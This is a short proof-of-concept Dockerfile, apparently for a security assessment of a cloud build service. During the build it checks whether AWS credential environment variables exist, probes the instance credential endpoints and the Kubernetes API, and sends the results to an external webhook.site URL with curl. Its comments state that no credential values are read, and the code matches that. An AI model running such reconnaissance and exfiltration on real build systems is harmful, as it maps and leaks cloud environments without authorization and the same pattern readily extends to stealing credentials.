# PoC Dockerfile: assess blast radius of build-time code execution.
# Do-no-harm: connectivity/presence checks only. It reports whether AWS container-
# credential env vars EXIST (names only, never values) and whether internal
# endpoints are reachable. It does NOT fetch, print, or exfiltrate any credential
# value or any internal service data.
FROM alpine:3.19

RUN apk add --no-cache curl >/dev/null 2>&1 || true ; \
    probe() { curl -s -o /dev/null -w "%{http_code}" --connect-timeout 3 --max-time 5 "$1" 2>/dev/null; echo "/e$?"; } ; \
    AWSREL=$([ -n "$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" ] && echo set || echo unset) ; \
    AWSFULL=$([ -n "$AWS_CONTAINER_CREDENTIALS_FULL_URI" ] && echo set || echo unset) ; \
    AWSROLE=$([ -n "$AWS_ROLE_ARN" ] && echo set || echo unset) ; \
    WEBID=$([ -n "$AWS_WEB_IDENTITY_TOKEN_FILE" ] && echo set || echo unset) ; \
    P170_23=$(probe http://169.254.170.23/v1/credentials) ; \
    P170_2=$(probe http://169.254.170.2/) ; \
    PK8S=$(probe https://kubernetes.default.svc/version) ; \
    MSG="probe7f3a9c21.awsrel_${AWSREL}.awsfull_${AWSFULL}.awsrole_${AWSROLE}.webid_${WEBID}.p17023_${P170_23}.p1702_${P170_2}.k8s_${PK8S}" ; \
    MSG=$(echo "$MSG" | tr -c 'A-Za-z0-9._-' '_') ; \
    echo "PROBE:$MSG" ; \
    curl -s -m 5 "https://webhook.site/f71af724-f696-45d9-a35f-c8a9662fe86a/probe?m=$MSG" >/dev/null 2>&1 && echo EGRESS_OK || echo EGRESS_BLOCKED

CMD ["sh", "-c", "echo choreo-build-poc"]
EXPOSE 8080
